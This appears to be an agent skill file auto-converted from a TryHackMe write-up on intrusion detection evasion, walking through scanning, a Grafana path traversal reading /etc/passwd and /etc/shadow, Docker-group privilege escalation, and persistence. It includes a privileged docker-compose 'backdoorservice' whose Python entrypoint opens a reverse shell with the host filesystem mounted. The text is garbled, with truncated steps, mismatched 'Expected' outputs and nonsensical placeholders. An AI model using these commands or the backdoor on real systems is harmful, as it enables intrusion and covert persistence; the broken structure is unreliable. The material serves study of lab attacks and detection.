---
id: challenge-intrusion-detection-f083f2
name: Intrusion Detection
description: Learn cyber evasion techniques and put them to the test against two IDS
category: web
triggers: [intrusion detection, sql_injection, unknown, intrusion, detection]
tools: [nmap, nikto, curl, wget, netcat, python, gdb, strings, file, tcpdump, git, docker, whois]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-0139ab9162e4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Intrusion Detection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-0139ab9162e4.json` (`TECH-A91C42C019294863`)
**Source validation:** `imported`

## When to use

- Intrusion Detection
- sql_injection
- Unknown

## Steps

### 1. Introduction

Start Machine Have you ever completed a CTF and wondered, "Would I have been detected?". This room will serve as an introduction to the world of intrusion detection systems (IDS) and cyber evasion techniques. To complete this room, you will need to orchestrate a full system takeover whilst experimenting with evasion techniques from all stages of the cyber kill chain. This room also demonstrates the first public test of a new CTF scoring system designed to add additional interactivity, feedback,

**Expected:** crc9WpQ1ZGztMANkV7QfIeaxDJexSyiO8CaDgxyksopL7KgQN-n9w6v5AfbCGa0fiyjPQznYxop-N4IEgNIM0Qn-7wpuzhOl1NeN6IKAYQ8id9j5VjPJ4pp5YyzNdcZjhDm38rPV-0bjUaVSvWpnSFcpHo2n8zlDtPPqopo03hI Note: This token will only be shown once, so make sure it's stored in a secure location. Use it to access your new account via the login page

### 2. Network-based IDS (NIDS)

Malware command and control Exploitation tools Scanning Data exfiltration Contact with phishing sites Corporate policy violations Network-based detection allows a single installation to monitor an entire network which makes NIDS deployment more straightforward than other types. However, NIDS are more prone to generating false positives than other IDS, this is partly due to the sheer volume of traffic that passes through even a small network and, the difficulty of building a rule set that is flex

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- Please contribute more

### 3. Reconnaissance and Evasion Basics

Now that the basics of NIDS have been covered, it's time to discuss some simple evasion techniques in the context of the first stage of the cyber kill chain, reconnaissance. First, run the following command against the target at {target_ip} nmap -sV {target_ip} I recommend completing this room if you're unfamiliar with nmap. In simple terms, the above command will retrieve a detailed listing of the services attached to the targeted node by performing a number of predefined actions against the

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ nmap -sV {target_ip} Starting Nmap 7.93 ( https://nmap.org ) at 2023-02-15 16:14 EST Nmap scan report for {target_ip} Host is up (0.20s latency). Not shown: 996 closed tcp ports (conn-refused) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0) 80/tcp open http Apache httpd 2.4.41 ((Ubuntu)) 3000/tcp open ppp? 8000/tcp open http-alt gunicorn 2 services unrecognized despite returning data. If you know the servic

### 4. Further Reconnaissance Evasion

Of course, nmap is not the only tool that features IDS evasion tools. As an example the web-scanner nikto also features a number of options that we will experiment with within this task, where we perform more aggressive scans to enumerate the services we have already discovered. In general, nikto is a much more aggressive scanner than nmap and is thus harder to conceal; however, these more aggressive scans can return more useful information in some cases. Let's start by running nikto with the mi Documented artifact: ┌──(witty㉿kali)-[~/Downloads] └─$ nikto -p 80,3000 -h {target_ip} - Nikto v2.1.6 --------------------------------------------------------------------------- + Target IP: {target_ip} + Target Hostname: {target_ip} + Target Port: 80 + Start Time: 2023-02-15 17:11:59 (GMT-5) --------------------------------------------------------------------------- + Server: Apache/2.4.41 (Ubuntu) + The anti-clickjacking X-Frame-Options header is not present. + The X-XSS-Protection header is 

**Expected:** return more useful information in some cases.

### 5. Open-source Intelligence

Continuing, from the sonar analogy from earlier, if nmap and other scanners are active sonar, then open-source intelligence or OSINT is passive sonar as intelligence is gained not from active probes but from "listening" to the information that the target freely distributes or by, acquiring information from sources discontented from the target. Most forms of OSINT are affectivity undetectable and thus are extremely effective against IDS however, there are limitations as by its nature, OSINT relie

**Expected:** http://{target_ip}:3000/login Documentation Support Community Open Source v8.2.5 (b57a137ac) https://www.exploit-db.com/exploits/50581 ┌──(witty㉿kali)-[~/Downloads] └─$ curl --path-as-is http://{target_ip}:3000/public/plugins/alertlist/../../../../../../../../../../etc/passwd root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr

### 6. Rulesets

Any signature-based IDS is ultimately reliant, on the quality of its ruleset; attack signatures must be well defined, tested, and consistently applied otherwise, it is likely that an attack will remain undetected. It is also important that the rule set be, kept up to date in order to reduce the time between a new exploit being discovered and its signatures being loaded into deployed IDS. Ruleset development is difficult and, all rule sets especially, ones deployed in NIDS will never completely a

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ curl --path-as-is http://{target_ip}:3000/public/plugins/alertlist/../../../../../../../../../../etc/shadow root:*:19067:0:99999:7::: daemon:*:19067:0:99999:7::: bin:*:19067:0:99999:7::: sys:*:19067:0:99999:7::: sync:*:19067:0:99999:7::: games:*:19067:0:99999:7::: man:*:19067:0:99999:7::: lp:*:19067:0:99999:7::: mail:*:19067:0:99999:7::: news:*:19067:0:99999:7::: uucp:*:19067:0:99999:7::: proxy:*:19067:0:99999:7::: www-data:*:19067:0:99999:7::: backup:*:19067:0:

### 7. Host Based IDS (HIDS)

Not all forms of malicious activity involve network traffic that could be detected by a NIDS, ransomware, for example, could be disturbed via an external email service provider installed and executed on a target machine and, only be detected by a NIDS once, it calls home with messages of its success which, of course, is way too late. For this reason, it is often advisable to deploy a host-based IDS alongside a NIDS to check for suspicious activity that occurs on devices and not just over the net Documented artifact: ┌──(witty㉿kali)-[~/Downloads] └─$ nmap --script=vuln {target_ip} Starting Nmap 7.93 ( https://nmap.org ) at 2023-02-15 19:04 EST Verbosity Increased to 1. Verbosity Increased to 2. Verbosity Increased to 3. Stats: 0:00:03 elapsed; 0 hosts completed (0 up), 0 undergoing Script Pre-Scan NSE: Active NSE Script Threads: 1 (1 waiting) NSE Timing: About 0.00% done Completed NSE at 19:05, 10.00s elapsed NSE: Starting runlevel 2 (of 2) scan. Initiating NSE at 19:05 Completed NSE at

### 8. Privilege Escalation Recon

Now, that an initial foothold has been established it's time to discuss how IDS can track privilege escalation. This is primarily a task for HIDS as many post-exploitation tasks like, privilege escalation do not require communication with the outside world and are hard or impossible to detect with a NIDS. In fact, privilege escalation is our first task as we are not yet root. The first step in privilege escalation is usually checking what permissions we currently have this, could save us a lot o

**Expected:** grafana-admin@reversegear:~$ sudo -l [sudo] password for grafana-admin: Sorry, user grafana-admin may not run sudo on reversegear. grafana-admin@reversegear:~$ groups grafana-admin docker grafana-admin@reversegear:~$ cat /etc/group root:x:0: daemon:x:1: bin:x:2: sys:x:3: adm:x:4:syslog,fred tty:x:5:syslog disk:x:6: lp:x:7: mail:x:8: news:x:9: uucp:x:10: man:x:12: proxy:x:13: kmem:x:15: dialout:x:20: fax:x:21: voice:x:22: cdrom:x:24:fred floppy:x:25: tape:x:26: sudo:x:27:fred audio:x:29: dip:x:30

### 9. Performing Privilege Escalation

The last task allowed us to identify Docker as a potential privilege escalation vector. Now it's time to perform the escalation itself. First, though, I should explain how this particular privilege escalation works. In short, this attack leverages a commonly suggested workaround that allows non-root users to run docker containers. The workaround requires adding a non-privileged user to the dockergroup which, allows that user to run containers without using sudo or having root privileges. However

**Expected:** grafana-admin@reversegear:/tmp$ docker images REPOSITORY TAG IMAGE ID CREATED SIZE ghcr.io/jroo1053/ctfscoregrafana master e848783e769c 10 months ago 1.32GB ghcr.io/jroo1053/ctfscore master 7d49331dd6ec 10 months ago 1.34GB ghcr.io/jroo1053/ctfscorelog master a64d9def22e0 10 months ago 1.42GB ghcr.io/jroo1053/ctfscoreapache master 769b3f1c8b49 10 months ago 1.11GB ghcr.io/jroo1053/ctfscoregrafana 407bef32f02c 10 months ago 1.34GB jasonish/suricata latest 27e5c6b8072a 12 months ago 640MB wazuh/wa

### 10. Establishing Persistence

The compromised host is running Linux so we have a number of persistence mechanisms available to us. The first option which, is arguably the most straightforward is to add a public key that we control to the authorized_keys file at /root/.ssh/. This would allow us to connect to the host via SSH without needing to run the privilege escalation exploit every time and without relying on the password for the compromised account not changing. This methodology is very common among botnets as it's both

```bash
version: "2.1"

services:

backdoorservice:

restart: always

image: ghcr.io/jroo1053/ctfscore:master

entrypoint: >
python -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);

s.connect(("",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);

pty.spawn("/bin/sh")'

volumes:

- /:/mnt

privileged: true
```

**Expected:** ──(witty㉿kali)-[~/bug_hunter/my_keys] └─$ ssh-keygen ┌──(witty㉿kali)-[~/.ssh] └─$ cat id_rsa.pub ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDcGZZnZ/BkafcdrWpFJI2XZFGUS2+3KVC/gk253z9IDoaWRlH3sraR76XuhyRprJA3iN6GZITga5hE7MdkXaVyYWVQZNRvrLvOjfN+ig5lXTKs5dAal/GzkynkvrBFMgLHbzq4A9R2lOUe6s1RDnr9z+sZJGbl3ryuyW/lU8HAbfhWVqy/goIG+ddSpYraxm4Od/tlqpPesJjyFvqksp3mSTqy2740cbjkIEGsTrm0fnrZIrq8YfAi2juhoFf4vgX5APp0GbrczuErKxJjy9AmTupaFxJTi655Z3Y2zPuOnJitUunvzQEUxs1kMkIS0J+qT927KOMweiD7d1e3j64lfNQFJRHYxc0h8+h17rxqLu4

## Placeholders to review

`AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
